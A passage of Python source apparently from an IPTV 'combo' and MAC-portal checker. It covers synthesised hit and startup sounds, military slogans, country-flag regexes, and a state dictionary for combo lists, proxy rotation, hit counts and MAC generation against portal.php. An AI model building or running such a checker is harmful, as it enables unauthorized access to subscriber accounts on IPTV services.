                    _play_sound_windows(sf)
                else:
                    _play_sound_unix(sf)
            except Exception:
                pass
        except Exception:
            _time.sleep(0.1)


def _start_sound_worker():
    global SOUND_WORKER_THREAD
    try:
        if SOUND_WORKER_THREAD is None or not SOUND_WORKER_THREAD.is_alive():
            SOUND_WORKER_THREAD = _threading.Thread(
                target=_sound_worker, daemon=True, name="sound-worker")
            SOUND_WORKER_THREAD.start()
    except Exception:
        pass
    return SOUND_WORKER_THREAD


def _generate_beep_wav(path, freq=1200, duration=0.11,
                       volume=0.55, rate=22050, pulses=1, gap=0.09):
    try:
        if not path:
            return False
        if _C.path.exists(path) and _C.path.getsize(path) > 1000:
            return True
        total = pulses * (duration + gap)
        n = int(rate * total)
        with _wave.open(path, 'w') as w:
            w.setnchannels(1)
            w.setsampwidth(2)
            w.setframerate(rate)
            for i in range(n):
                t = i / rate
                pi = int(t / (duration + gap))
                ti = t - pi * (duration + gap)
                if ti <= duration:
                    env = min(1.0, ti / 0.005) * \
                        min(1.0, (duration - ti) / 0.010)
                    val = int(
                        volume *
                        32767 *
                        _math.sin(
                            2 *
                            _math.pi *
                            freq *
                            ti) *
                        env)
                else:
                    val = 0
                val = max(-32767, min(32767, val))
                w.writeframes(_struct.pack('<h', val))
        return True
    except Exception:
        return False


def _generate_better_startup_wav(path):
    """Layered cinematic bass-swell startup ~3.2s."""
    try:
        rate = 22050
        duration = 3.2
        n = int(rate * duration)
        with _wave.open(path, 'w') as w:
            w.setnchannels(1)
            w.setsampwidth(2)
            w.setframerate(rate)
            frames = bytearray()
            for i in range(n):
                t = i / rate
                attack = min(1.0, t / 0.6)
                release = max(0.0, min(1.0, (duration - t) / 1.2))
                env = attack * release
                bass = 0.30 * _math.sin(2 * _math.pi * 55 * t) * env
                fifth = 0.14 * _math.sin(2 * _math.pi * 82.5 * t) * env
                rumble = 0.10 * _math.sin(2 * _math.pi * 28 * t) * attack
                if 0.3 <= t <= 2.8:
                    prog = (t - 0.3) / 2.5
                    sf = 110 + prog * 220
                    senv = min(prog * 2.5, 1.0) * \
                        max(0.0, 1.0 - max(0.0, prog - 0.7) / 0.3)
                    sweep = 0.22 * _math.sin(2 * _math.pi * sf * t) * senv
                else:
                    sweep = 0.0
                val = int((bass + fifth + rumble + sweep) * 32767)
                frames.extend(_struct.pack('<h', max(-32767, min(32767, val))))
            w.writeframes(bytes(frames))
        return True
    except Exception:
        return False


def _generate_better_hit_wav(path):
    """Sharp metallic impact ~0.45s with harmonic ring."""
    try:
        rate = 22050
        duration = 0.45
        n = int(rate * duration)
        with _wave.open(path, 'w') as w:
            w.setnchannels(1)
            w.setsampwidth(2)
            w.setframerate(rate)
            frames = bytearray()
            for i in range(n):
                t = i / rate
                env = (
                    t / 0.002) if t < 0.002 else _math.exp(-((t - 0.002) / 0.12) * 2.5)
                ring1 = 0.45 * _math.sin(2 * _math.pi * 1047 * t)
                ring2 = 0.25 * _math.sin(2 * _math.pi * 1568 * t)
                ring3 = 0.12 * _math.sin(2 * _math.pi * 2093 * t)
                click_env = max(0.0, 1.0 - t / 0.015)
                click = 0.35 * (_random.random() * 2 - 1) * click_env
                thump_env = max(0.0, 1.0 - t / 0.08)
                thump = 0.30 * _math.sin(2 * _math.pi * 120 * t) * thump_env
                val = int(
                    (ring1 + ring2 + ring3 + click + thump) * env * 32767)
                frames.extend(_struct.pack('<h', max(-32767, min(32767, val))))
            w.writeframes(bytes(frames))
        return True
    except Exception:
        return False


def _build_beeps():
    try:
        _C.makedirs(sounds_dir(), exist_ok=True)
        _generate_beep_wav(
            RADAR_BEEP_FILE,
            freq=1550,
            duration=0.075,
            volume=0.55,
            pulses=1,
            gap=0.06)
        _generate_better_hit_wav(HIT_BEEP_FILE)
        _generate_better_hit_wav(HIT_FAST_WAV)
        try:
            if not (_C.path.exists(ABORT_SOUND_FILE)
                    and _C.path.getsize(ABORT_SOUND_FILE) > 1000):
                rate = 22050
                dur = 0.16
                gap = 0.06
                pulses = 3
                with _wave.open(ABORT_SOUND_FILE, 'w') as w:
                    w.setnchannels(1)
                    w.setsampwidth(2)
                    w.setframerate(rate)
                    freqs = [900, 700, 500]
                    for k in range(pulses):
                        f = freqs[k % len(freqs)]
                        n = int(rate * dur)
                        for i in range(n):
                            env = min(1.0, i / (rate * 0.005)) * \
                                min(1.0, (n - i) / (rate * 0.010))
                            v = int(
                                0.65 *
                                32767 *
                                _math.sin(
                                    2 *
                                    _math.pi *
                                    f *
                                    i /
                                    rate) *
                                env)
                            v = max(-32767, min(32767, v))
                            w.writeframes(_struct.pack('<h', v))
                        ng = int(rate * gap)
                        for _ in range(ng):
                            w.writeframes(_struct.pack('<h', 0))
        except Exception:
            pass
        return True
    except Exception:
        return False


def _download_hit_sound():
    global SOUND_DOWNLOADED, HIT_SOUND_FILE
    try:
        _C.makedirs(sounds_dir(), exist_ok=True)
    except Exception:
        pass
    try:
        if HIT_SOUND_FILE and _C.path.exists(
                HIT_SOUND_FILE) and _C.path.getsize(HIT_SOUND_FILE) > 1000:
            SOUND_DOWNLOADED = True
            return True
    except Exception:
        pass
    headers = {"User-Agent": _ua(), "Accept": "*/*"}
    try:
        r = _requests.get(
            HIT_SOUND_URL,
            headers=headers,
            timeout=20,
            stream=True)
        if r.status_code == 200:
            tmp = HIT_SOUND_FILE + f".{_PID}.part"
            with open(tmp, 'wb') as f:
                for chunk in r.iter_content(chunk_size=8192):
                    if chunk:
                        f.write(chunk)
            if _C.path.getsize(tmp) > 1000:
                try:
                    _C.replace(tmp, HIT_SOUND_FILE)
                except Exception:
                    _shutil.move(tmp, HIT_SOUND_FILE)
                SOUND_DOWNLOADED = True
                return True
            try:
                _C.remove(tmp)
            except Exception:
                pass
    except Exception:
        pass
    return False


def _download_startup_sound():
    global STARTUP_SOUND_DOWNLOADED
    try:
        _C.makedirs(sounds_dir(), exist_ok=True)
    except Exception:
        pass
    try:
        if STARTUP_SOUND_FILE and _C.path.exists(
                STARTUP_SOUND_FILE) and _C.path.getsize(STARTUP_SOUND_FILE) > 1000:
            STARTUP_SOUND_DOWNLOADED = True
            return True
    except Exception:
        pass
    headers = {"User-Agent": _ua(), "Accept": "*/*"}
    urls = [STARTUP_SOUND_URL] + list(STARTUP_SOUND_ALTERNATES)
    for url in urls:
        try:
            r = _requests.get(url, headers=headers, timeout=25, stream=True)
            if r.status_code != 200:
                continue
            tmp = STARTUP_SOUND_FILE + f".{_PID}.part"
            with open(tmp, 'wb') as f:
                for chunk in r.iter_content(chunk_size=8192):
                    if chunk:
                        f.write(chunk)
            if _C.path.getsize(tmp) > 1000:
                try:
                    _C.replace(tmp, STARTUP_SOUND_FILE)
                except Exception:
                    _shutil.move(tmp, STARTUP_SOUND_FILE)
                STARTUP_SOUND_DOWNLOADED = True
                return True
            try:
                _C.remove(tmp)
            except Exception:
                pass
        except Exception:
            continue
    return False


# ═══════════════════════════════════════════════════════════════════
#  V6 SOUND SYSTEM — distinct cinematic startup + cyber-metallic hit
#  Generated as WAV. Bypasses MP3 download cache entirely.
# ═══════════════════════════════════════════════════════════════════
def _v6_generate_startup():
    """4.0s cinematic: sub-rumble -> rising sweep -> massive impact boom -> echo tail."""
    try:
        path = V6_STARTUP_WAV
        if not path:
            return False
        try:
            _C.makedirs(_C.path.dirname(path), exist_ok=True)
        except Exception:
            pass
        rate = 22050
        duration = 4.0
        n = int(rate * duration)
        with _wave.open(path, 'w') as w:
            w.setnchannels(1)
            w.setsampwidth(2)
            w.setframerate(rate)
            frames = bytearray()
            for i in range(n):
                t = i / rate
                # PHASE 1: sub-bass rumble 0-0.9s
                if 0 <= t < 0.9:
                    p1 = 0.36 * _math.sin(2 * _math.pi *
                                          38 * t) * min(1.0, t / 0.45)
                else:
                    p1 = 0.0
                # PHASE 2: rising sweep 0.4-2.4s (saw-like with harmonics)
                if 0.4 <= t <= 2.4:
                    prog = (t - 0.4) / 2.0
                    sf = 180 + prog * 640  # 180Hz -> 820Hz
                    senv = min(prog * 2.2, 1.0) * \
                        max(0.0, 1.0 - max(0.0, prog - 0.78) / 0.22)
                    sweep = 0.28 * _math.sin(2 * _math.pi * sf * t)
                    sweep += 0.15 * _math.sin(2 * _math.pi * sf * 1.5 * t)
                    sweep += 0.09 * _math.sin(2 * _math.pi * sf * 2.0 * t)
                    sweep *= senv
                else:
                    sweep = 0.0
                # PHASE 3: massive impact boom 2.4-3.3s
                if 2.4 <= t <= 3.3:
                    bt = t - 2.4
                    benv = _math.exp(-bt * 4.2)
                    boom = 0.58 * _math.sin(2 * _math.pi * 45 * bt) * benv
                    boom += 0.32 * _math.sin(2 * _math.pi * 90 * bt) * benv
                    boom += 0.16 * _math.sin(2 * _math.pi * 180 * bt) * benv
                else:
                    boom = 0.0
                # PHASE 4: sub-bass echo tail 3.0-4.0s
                if 3.0 <= t <= 4.0:
                    tt = t - 3.0
                    tenv = _math.exp(-tt * 2.0) * 0.22
                    tail = 0.16 * _math.sin(2 * _math.pi * 55 * tt) * tenv
                else:
                    tail = 0.0
                val = int((p1 + sweep + boom + tail) * 32767)
                frames.extend(_struct.pack('<h', max(-32767, min(32767, val))))
            w.writeframes(bytes(frames))
        return True
    except Exception:
        return False


def _v6_generate_hit():
    """0.55s cyber-metallic hit: sharp click -> dual-ring -> low thump -> chime tail."""
    try:
        path = V6_HIT_WAV
        if not path:
            return False
        try:
            _C.makedirs(_C.path.dirname(path), exist_ok=True)
        except Exception:
            pass
        rate = 22050
        duration = 0.55
        n = int(rate * duration)
        with _wave.open(path, 'w') as w:
            w.setnchannels(1)
            w.setsampwidth(2)
            w.setframerate(rate)
            frames = bytearray()
            for i in range(n):
                t = i / rate
                attack = (t / 0.005) if t < 0.005 else 1.0
                # Main metallic dual-ring tone
                env_main = _math.exp(-t * 5.5) if t > 0.003 else 0.0
                tone = (0.50 * _math.sin(2 * _math.pi * 900 * t)
                        + 0.30 * _math.sin(2 * _math.pi * 1800 * t)
                        + 0.18 * _math.sin(2 * _math.pi * 2700 * t))
                # High shimmer ring
                env_ring = _math.exp(-t * 3.0) * 0.25
                ring = _math.sin(2 * _math.pi * 4500 * t) * env_ring
                # Low thump
                env_thump = _math.exp(-t * 12.0) * 0.50
                thump = _math.sin(2 * _math.pi * 120 * t) * env_thump
                # Late chime resonance
                if 0.15 <= t <= 0.55:
                    ct = t - 0.15
                    chime = _math.sin(2 * _math.pi * 3200 * ct) * \
                        _math.exp(-ct * 8.0) * 0.15
                else:
                    chime = 0.0
                val = int((tone * env_main + ring + thump + chime)
                          * attack * 32767 * 0.90)
                frames.extend(_struct.pack('<h', max(-32767, min(32767, val))))
            w.writeframes(bytes(frames))
        return True
    except Exception:
        return False


def _v6_ensure_sounds():
    """Generate V6 WAVs once. Marker prevents regen on every boot."""
    try:
        marker = _C.path.join(sounds_dir(), '.v6_sounds_ok')
        if _C.path.isfile(marker):
            return True
    except Exception:
        pass
    s_ok = False
    h_ok = False
    try:
        s_ok = _v6_generate_startup()
    except Exception:
        pass
    try:
        h_ok = _v6_generate_hit()
    except Exception:
        pass
    if s_ok and h_ok:
        try:
            with open(marker, 'w') as f:
                f.write(str(_time.time()))
        except Exception:
            pass
    return s_ok and h_ok


def init_sound_system():
    try:
        _C.makedirs(sounds_dir(), exist_ok=True)
    except Exception:
        pass
    # V6: generate brand-new WAVs (bypasses MP3 cache bug)
    try:
        _v6_ensure_sounds()
    except Exception:
        pass
    try:
        _check_sound_player()
    except Exception:
        pass
    try:
        _build_beeps()
    except Exception:
        pass
    try:
        _download_hit_sound()
    except Exception:
        pass
    try:
        _download_startup_sound()
    except Exception:
        pass
    # Startup WAV fallback if MP3 download failed
    try:
        global STARTUP_SOUND_FILE, STARTUP_SOUND_DOWNLOADED
        if not (STARTUP_SOUND_DOWNLOADED and _C.path.exists(STARTUP_SOUND_FILE)
                and _C.path.getsize(STARTUP_SOUND_FILE) > 1000):
            _fb = _C.path.join(sounds_dir(), 'startup_fallback.wav')
            if _generate_better_startup_wav(_fb):
                STARTUP_SOUND_FILE = _fb
                STARTUP_SOUND_DOWNLOADED = True
    except Exception:
        pass
    try:
        _start_sound_worker()
    except Exception:
        pass
    return SOUND_DOWNLOADED


def _enqueue_sound(path, replace=False):
    try:
        if not SOUND_PLAY_ENABLED or not path:
            return
        if not _C.path.exists(path):
            return
        if replace:
            try:
                while True:
                    SOUND_QUEUE.get_nowait()
            except _queue.Empty:
                pass
        try:
            SOUND_QUEUE.put_nowait(path)
        except _queue.Full:
            pass
    except Exception:
        pass


# ── PATCH v3.3.5 — HIT SOUND THROTTLE ──
_HIT_SOUND_LAST = [0.0]


def play_hit_sound():
    try:
        if not SOUND_PLAY_ENABLED:
            return
        now = _time.time()
        if now - _HIT_SOUND_LAST[0] < 0.4:
            return
        _HIT_SOUND_LAST[0] = now
        # CUSTOM MP3 takes priority
        try:
            if CUSTOM_HIT_FILE and _C.path.isfile(CUSTOM_HIT_FILE) and _C.path.getsize(CUSTOM_HIT_FILE) > 1000:
                _play_now_async(CUSTOM_HIT_FILE)
                return
        except Exception:
            pass
        # V6: use new cyber-metallic WAV if generated
        try:
            if V6_HIT_WAV and _C.path.isfile(
                    V6_HIT_WAV) and _C.path.getsize(V6_HIT_WAV) > 1000:
                _play_now_async(V6_HIT_WAV)
                return
        except Exception:
            pass
        # fallback to old path
        if HIT_FAST_WAV and _C.path.exists(HIT_FAST_WAV):
            _play_now_async(HIT_FAST_WAV)
        elif HIT_BEEP_FILE and _C.path.exists(HIT_BEEP_FILE):
            _play_now_async(HIT_BEEP_FILE)
    except Exception:
        pass


def play_startup_sound():
    try:
        if not SOUND_PLAY_ENABLED:
            return
        # CUSTOM MP3 takes priority
        try:
            if CUSTOM_STARTUP_FILE and _C.path.isfile(CUSTOM_STARTUP_FILE) and _C.path.getsize(CUSTOM_STARTUP_FILE) > 1000:
                _enqueue_sound(CUSTOM_STARTUP_FILE, replace=True)
                return
        except Exception:
            pass
        # V6: play new cinematic WAV if it exists (bypasses old cached MP3)
        try:
            if V6_STARTUP_WAV and _C.path.isfile(
                    V6_STARTUP_WAV) and _C.path.getsize(V6_STARTUP_WAV) > 1000:
                _enqueue_sound(V6_STARTUP_WAV, replace=True)
                return
        except Exception:
            pass
        # fallback to old path
        if STARTUP_SOUND_DOWNLOADED and STARTUP_SOUND_FILE and _C.path.exists(
                STARTUP_SOUND_FILE):
            _enqueue_sound(STARTUP_SOUND_FILE, replace=False)
    except Exception:
        pass


def play_abort_sound():
    try:
        if not SOUND_PLAY_ENABLED:
            return
        if ABORT_SOUND_FILE and _C.path.exists(ABORT_SOUND_FILE):
            _enqueue_sound(ABORT_SOUND_FILE, replace=True)
            return
        for _ in range(3):
            sys.stdout.write('\a')
            sys.stdout.flush()
            _time.sleep(0.18)
    except Exception:
        pass


def play_standby_sound():
    try:
        if not SOUND_PLAY_ENABLED:
            return
        if RADAR_BEEP_FILE and _C.path.exists(RADAR_BEEP_FILE):
            _enqueue_sound(RADAR_BEEP_FILE, replace=True)
    except Exception:
        pass


STOP_FLAG = _threading.Event()
PAUSE_FLAG = _threading.Event()
RESTART_FLAG = _threading.Event()
EXIT_FLAG = _threading.Event()
_IN_DIALOG = _threading.Event()
_TERMIOS_SAVED = [None]


class _RadarBeep:
    def __init__(self): self._thread = None; self._running = False; self._interval = [
        1.05]; self._boost_until = [0.0]

    def start(self):
        try:
            if self._running:
                return
            self._running = True
            self._thread = _threading.Thread(
                target=self._loop, daemon=True, name="radar-beep")
            self._thread.start()
        except Exception:
            pass

    def stop(self): self._running = False

    def boost(self, seconds=3.2):
        try:
            self._boost_until[0] = _time.time() + seconds
        except Exception:
            pass

    def _play(self):
        try:
            if not SOUND_PLAY_ENABLED:
                return
            if not STATE.get('radar_beep_enabled', True):
                return
            if not RADAR_BEEP_FILE or not _C.path.exists(RADAR_BEEP_FILE):
                return
            if _platform.system() == 'Windows':
                try:
                    import winsound
                    winsound.PlaySound(
                        RADAR_BEEP_FILE,
                        winsound.SND_FILENAME | winsound.SND_ASYNC)
                    return
                except Exception:
                    pass
            _play_sound_unix(RADAR_BEEP_FILE)
        except Exception:
            pass

    def _loop(self):
        while self._running and not STOP_FLAG.is_set():
            try:
                if not STATE.get('radar_beep_enabled', True):
                    _time.sleep(0.40)
                    continue
                if PAUSE_FLAG.is_set() or STATE.get('sound_muted', False):
                    _time.sleep(0.25)
                    continue
                if not STATE.get('running'):
                    _time.sleep(0.35)
                    continue
                boosted = _time.time() < self._boost_until[0]
                self._play()
                interval = 0.20 if boosted else self._interval[0]
                end = _time.time() + interval
                while _time.time() < end and self._running and not STOP_FLAG.is_set():
                    _time.sleep(0.05)
            except Exception:
                _time.sleep(0.25)


RADAR_BEEP = _RadarBeep()


def _radar_beep_sequence():
    def _worker():
        try:
            if _C.name == 'nt':
                try:
                    import winsound
                    for _ in range(3):
                        if RADAR_BEEP_FILE:
                            winsound.PlaySound(
                                RADAR_BEEP_FILE, winsound.SND_FILENAME | winsound.SND_ASYNC)
                        _time.sleep(0.09)
                except Exception:
                    pass
            else:
                for _ in range(3):
                    try:
                        if RADAR_BEEP_FILE and _C.path.exists(RADAR_BEEP_FILE):
                            _play_sound_unix(RADAR_BEEP_FILE)
                        else:
                            sys.stdout.write('\a')
                            sys.stdout.flush()
                    except Exception:
                        pass
                    _time.sleep(0.09)
        except Exception:
            pass
    try:
        _threading.Thread(target=_worker, daemon=True, name="hit-beep").start()
    except Exception:
        pass


class _SoundShim:
    def __init__(self): self.enabled = True

    def play_gun_shot(self):
        if self.enabled:
            play_hit_sound()

    def play_hit_sound(self):
        if self.enabled:
            _radar_beep_sequence()

    def play_abort(self):
        if self.enabled:
            play_abort_sound()

    def play_standby(self):
        if self.enabled:
            play_standby_sound()

    def play_startup(self):
        if self.enabled:
            play_startup_sound()

    def play_siren(self): pass
    def play_radar_ping(self): pass


SOUND = _SoundShim()

ORDERS = [
    "MAINTAIN RADIO SILENCE, SOLDIER.", "ALL UNITS HOLD THE LINE.", "COVER FIRE ON MY MARK.",
    "MOVE TO GRID ALPHA, DOUBLE TIME.", "TARGET LOCK CONFIRMED.", "RECON IN PROGRESS.",
    "NO SOLDIER LEFT BEHIND.", "FIRE ONLY ON MY COMMAND.", "STEALTH PROTOCOL ACTIVE.",
    "ADAPT. IMPROVISE. OVERCOME.", "WEAPONS FREE. REPEAT WEAPONS FREE.", "SECURE THE PERIMETER.",
    "SEMPER FIDELIS.", "NO RETREAT. NO SURRENDER.", "FORTUNE FAVORS THE BOLD.", "STAY FROSTY.",
    "ONE TEAM. ONE FIGHT.", "TRAIN HARD. FIGHT EASY.", "RADAR CONTACT. STAND BY.",
    "HOOAH, SOLDIER. DRIVE ON.", "KEEP YOUR HEAD ON A SWIVEL.", "ENGAGE AT WILL.",
    "HOSTILE ACTIVITY DETECTED.", "FALL BACK AND REGROUP.", "ADVANCE ON MY COMMAND.",
    "HOLD POSITION. WAIT FOR ORDERS.", "MISSION FIRST. PEOPLE ALWAYS.",
    "DISCIPLINE IS THE SOUL OF AN ARMY.", "INCOMING TRANSMISSION — STAY SHARP.",
    "CLEAR THE AO. MOVE MOVE MOVE.", "OVERWATCH ACTIVE. EYES ON TARGET.",
    "STAY LOW. STAY QUIET. STAY LETHAL.", "EVERY SOLDIER A SENTINEL.",
    "THE ONLY EASY DAY WAS YESTERDAY.", "PAIN IS WEAKNESS LEAVING THE BODY.", "LEAD FROM THE FRONT.",
    "DEATH BEFORE DISHONOR.", "IMPROVISE. ADAPT. OVERCOME.", "WHEN IN DOUBT, RELOAD.",
    "EYES OPEN. EARS UP. WEAPON READY.", "DEFEND THE FLAG.", "STAND YOUR GROUND.",
    "CHARLIE MIKE — CONTINUE MISSION.", "OSCAR MIKE — ON THE MOVE.", "BRAVO ZULU — WELL DONE.",
    "ROGER THAT, SOLDIER.", "COPY ALL. OUT.", "WE ARE THE SPEAR'S TIP.",
    "STEADY. STEADY. FIRE.", "FIX BAYONETS.", "LAST MAG, MAKE IT COUNT.", "NO QUARTER GIVEN.",
    "HONOR. COURAGE. COMMITMENT.", "HOLD THE LINE — WE ARE THE WALL.",
    "FIGHT TONIGHT. WIN TOMORROW.", "THE MISSION, THE MEN, THEN ME.",
    "DISCIPLINE EQUALS VICTORY.", "ASSAULT THE POSITION.", "BREACH AND CLEAR.",
    "SECTOR SECURED.", "MOVING TO PHASE TWO.", "RELOADING. COVER ME.",
    "STAY IN THE FIGHT, SOLDIER.", "NEVER LEAVE A COMBO UNCHECKED."]
_ORDER_LOCK = _threading.Lock()
_ORDER_IDX = [0]
_CUR_ORDER = [ORDERS[0]]


def _order_rotator():
    while True:
        try:
            _time.sleep(12)
            with _ORDER_LOCK:
                _ORDER_IDX[0] = (_ORDER_IDX[0] + 1) % len(ORDERS)
                _CUR_ORDER[0] = ORDERS[_ORDER_IDX[0]]
        except Exception:
            _time.sleep(2)


def current_order():
    with _ORDER_LOCK:
        return _CUR_ORDER[0]


COUNTRY_RULES = [
    (r'\b(usa?|united\s*states?|america|us\b|american)\b', '🇺🇸', 'US', 'USA'),
    (r'\b(uk|united\s*kingdom|england|britain|british|gb)\b', '🇬🇧', 'UK', 'UK'),
    (r'\b(ireland|irish|eire|irl|ie)\b', '🇮🇪', 'IE', 'Ireland'),
    (r'\b(australia|australian|aus)\b', '🇦🇺', 'AU', 'Australia'),
    (r'\b(canada|canadian|can)\b', '🇨🇦', 'CA', 'Canada'),
    (r'\b(new\s*zealand|kiwi|nz)\b', '🇳🇿', 'NZ', 'New Zealand'),
    (r'\b(france|french|fra)\b', '🇫🇷', 'FR', 'France'),
    (r'\b(germany|german|deu|ger)\b', '🇩🇪', 'DE', 'Germany'),
    (r'\b(italy|italian|ita)\b', '🇮🇹', 'IT', 'Italy'),
    (r'\b(spain|spanish|esp)\b', '🇪🇸', 'ES', 'Spain'),
    (r'\b(mexico|mexican|mex)\b', '🇲🇽', 'MX', 'Mexico'),
    (r'\b(brazil|brazilian|bra)\b', '🇧🇷', 'BR', 'Brazil'),
    (r'\b(india|indian|ind)\b', '🇮🇳', 'IN', 'India'),
    (r'\b(pakistan|pakistani|pak)\b', '🇵🇰', 'PK', 'Pakistan'),
    (r'\b(japan|japanese|jpn)\b', '🇯🇵', 'JP', 'Japan'),
    (r'\b(china|chinese|chn)\b', '🇨🇳', 'CN', 'China'),
    (r'\b(korea|korean|kor)\b', '🇰🇷', 'KR', 'Korea'),
    (r'\b(russia|russian|rus)\b', '🇷🇺', 'RU', 'Russia'),
    (r'\b(turkey|turkish|tur)\b', '🇹🇷', 'TR', 'Turkey'),
    (r'\b(greece|greek|grc)\b', '🇬🇷', 'GR', 'Greece'),
    (r'\b(portugal|portuguese|por)\b', '🇵🇹', 'PT', 'Portugal'),
    (r'\b(netherlands|dutch|ned)\b', '🇳🇱', 'NL', 'Netherlands'),
    (r'\b(sweden|swedish|swe)\b', '🇸🇪', 'SE', 'Sweden'),
    (r'\b(norway|norwegian|nor)\b', '🇳🇴', 'NO', 'Norway'),
    (r'\b(denmark|danish|dnk)\b', '🇩🇰', 'DK', 'Denmark'),
    (r'\b(poland|polish|pol)\b', '🇵🇱', 'PL', 'Poland'),
    (r'\b(ukraine|ukrainian|ukr)\b', '🇺🇦', 'UA', 'Ukraine'),
    (r'\b(romania|romanian|rou)\b', '🇷🇴', 'RO', 'Romania'),
    (r'\b(bulgaria|bulgarian|bgr)\b', '🇧🇬', 'BG', 'Bulgaria'),
    (r'\b(africa|african|afr)\b', '🌍', 'AF', 'Africa'),
    (r'\b(arab|arabic)\b', '🌍', 'AR', 'Arab'),
    (r'\b(asia|asian)\b', '🌏', 'AS', 'Asia'),
    (r'\b(europe|european|eu)\b', '🇪🇺', 'EU', 'Europe'),
    (r'\b(latin|latinos?)\b', '🌎', 'LA', 'Latin'),
    (r'\b(ex[-_\s]?yu|balkan)\b', '🌍', 'BK', 'Balkan'),
    (r'\benglish\b', '🇬🇧', 'EN', 'English')]
_FLAG_RE = [(re.compile(p, re.IGNORECASE), e, t, l)
            for p, e, t, l in COUNTRY_RULES]


# ── Country label → flag emoji (for group headers and summaries) ──
COUNTRY_LABEL_FLAGS = {}
for _rx, _emoji, _code, _lbl in COUNTRY_RULES:
    COUNTRY_LABEL_FLAGS[_lbl] = _emoji
COUNTRY_LABEL_FLAGS['Other'] = '🌐'
COUNTRY_LABEL_FLAGS['English'] = '🇬🇧'
COUNTRY_LABEL_FLAGS['Unknown'] = '❓'

# ── ISO country code (from geo API) → scanner label map ──
# Fixes UK missing from DNS-based COUNTRY FOUND list because
# ip-api.com returns 'GB' while our UK rule's internal code is 'UK'.
ISO_CC_TO_LABEL = {
    'US': 'USA', 'GB': 'UK', 'IE': 'Ireland', 'AU': 'Australia',
    'CA': 'Canada', 'NZ': 'New Zealand',
    'DE': 'Germany', 'FR': 'France', 'IT': 'Italy', 'ES': 'Spain',
    'NL': 'Netherlands', 'SE': 'Sweden', 'NO': 'Norway', 'DK': 'Denmark',
    'PL': 'Poland', 'UA': 'Ukraine', 'RO': 'Romania', 'BG': 'Bulgaria',
    'TR': 'Turkey', 'RU': 'Russia', 'MX': 'Mexico', 'BR': 'Brazil',
    'IN': 'India', 'PK': 'Pakistan', 'JP': 'Japan', 'CN': 'China',
    'KR': 'Korea', 'GR': 'Greece', 'PT': 'Portugal',
    'AF': 'Africa', 'EU': 'Europe',
}

# Priority order — English-labelled content AND English-speaking
# countries grouped first, in this exact order.
ENGLISH_COUNTRY_PRIORITY = ["English", "USA", "Canada", "Ireland", "UK",
                             "New Zealand", "Australia"]


def _cc_to_flag(cc):
    """Convert 'US' / 'GB' / 'IE' / etc. to flag emoji 🇺🇸 🇬🇧 🇮🇪."""
    try:
        if not cc or len(cc) != 2:
            return ''
        c = cc.upper()
        if not ('A' <= c[0] <= 'Z' and 'A' <= c[1] <= 'Z'):
            return ''
        return chr(0x1F1E6 + ord(c[0]) - 65) + chr(0x1F1E6 + ord(c[1]) - 65)
    except Exception:
        return ''


def detect_country_flag(text):
    if not text:
        return ('', '')
    try:
        style = flag_style()
    except Exception:
        style = 'text'
    for rx, emoji, code, lb in _FLAG_RE:
        try:
            if rx.search(text):
                return ((emoji if style == 'emoji' else code), lb)
        except Exception:
            continue
    return ('', '')


def group_by_country(cats):
    g = {}
    for c in cats:
        fl, lb = detect_country_flag(c)
        g.setdefault(lb if lb else 'Other', []).append(c)
    return g


STATE = {
    'running': False, 'portal': '', 'current_combo': '', 'status': 'Idle', 'status_code': '',
    'hits': 0, 'checked': 0, 'total': 0, 'errors': 0, 'start_time': 0, 'cpm': 0, 'hit_file': '',
    'threads': 512, 'hit_limit': 0, 'beep': True, 'last_hit_combo': '', 'server_ip': '-',
    'server_country': '-', 'server_cc': '', 'cloudflare': False, 'cs_enabled': False,
    'server_city': '-', 'server_tz': '-', 'server_isp': '-',
    'proxy_str': 'Inactive', 'proxy_rotate': 'random', 'sound_muted': False,
    'paused': False, 'last_action': '', 'radar_beep_enabled': True, 'combo_files': [],
    'active_combo_files': [],
    'delay_ms': 0, 'auto_save': True, 'proxy_type': 'mixed', 'proxy_on': False,
    'combo_alpha': '', 'combo_bravo': '', 'combo_charlie': '', 'check_url': '',
    'mac_combo_spartan': '', 'mac_combo_titan': '', 'mac_combo_vanguard': '',
    'theme': 'Nightfall',
    'waterfall_mode': 'none',
    'mac_gen_target': 0,
    'mac_gen_started_at': 0,
    'auto_check_updates': True, 'auto_update_proxies': True,
    'last_update_check': 0, 'last_proxy_refresh': 0,
    'latest_version': VERSION,
    'scan_mode': 'm3u',
    'mac_portal': '', 'mac_path': 'portal.php', 'mac_auto_path': True,
    'mac_hit_file': '',
    'mac_file_phantom': '', 'mac_file_viper': '', 'mac_file_raptor': '',
    'mac_pool_phantom': [], 'mac_pool_viper': [], 'mac_pool_raptor': [],
    'mac_autogen': True, 'mac_check_url': '',
    'mac_total_live': 0,
    'auto_fetch_proxies': False,
    'auto_fetch_combos': False,
    'use_loaded_only': False,
    'proxy_fetch_limit': 5000,
    'proxy_fetch_workers': 500,
    'combo_load_workers': 32,
    'mac_scan_workers': 256,
    'language': 'English',
    'saved_servers_refresh': False,
    'mac_fast_batch': 4,
    'mac_gen_mode': 'random',
    'min_expiry_days': 0,
    'nickname': '',
    'compact_hits': False,
    'vpn_enabled': False,
    'vpn_country': 'US',
    'vpn_mode': 'manual',
    'vpn_best': False,
    'last_target_type': '-',
    'radar_on': True,
}
HIT_SET = set()
HIT_LOCK = _threading.Lock()
STATE_LOCK = _threading.RLock()
HIT_LIMIT_REACHED = False
_ABORT_REQUESTED = _threading.Event()
_RESTART_DEPTH = [0]
_RESTART_MAX = 8

# ═══ FORWARD DECLARATIONS — resolved later in file ═══
# These names are referenced by functions defined earlier in the file.
# The real definitions appear later and overwrite these no-op stubs, so
# any early or out-of-order call will still be safe (0 NameError risk).
_PROXY_COUNTRY_MAP = {}
_PROXY_COUNTRY_LOCK = _threading.Lock()
_PORTAL_STATS = {}
_PORTAL_STATS_LOCK = _threading.Lock()


def _retry_enqueue(*a, **k): pass
def _retry_worker(*a, **k): pass
def _start_retry_worker(*a, **k): pass
def _stats_record(*a, **k): pass
def _stats_get_all(*a, **k): return {}
def _save_combo_progress(*a, **k): pass
def _load_combo_progress(*a, **k): return None
def _combo_progress_path(*a, **k): return ''
# ═════════════════════════════════════════════════════════════════


CONVERT_STATE = {
    "portal": "", "mac": "", "save_path": "",
    "m3u_source": "", "bouquet_name": "",
    "last_m3u": "", "last_bouquet": "",
}
CONVERT_LOCK = _threading.Lock()

_ERR_LOG = _collections.deque(maxlen=12)
_ERR_LOCK = _threading.Lock()

import sqlite3 as _sqlite3
_DEBUG_FEED = _collections.deque(maxlen=1000)
_DB_LOCK = _threading.Lock()
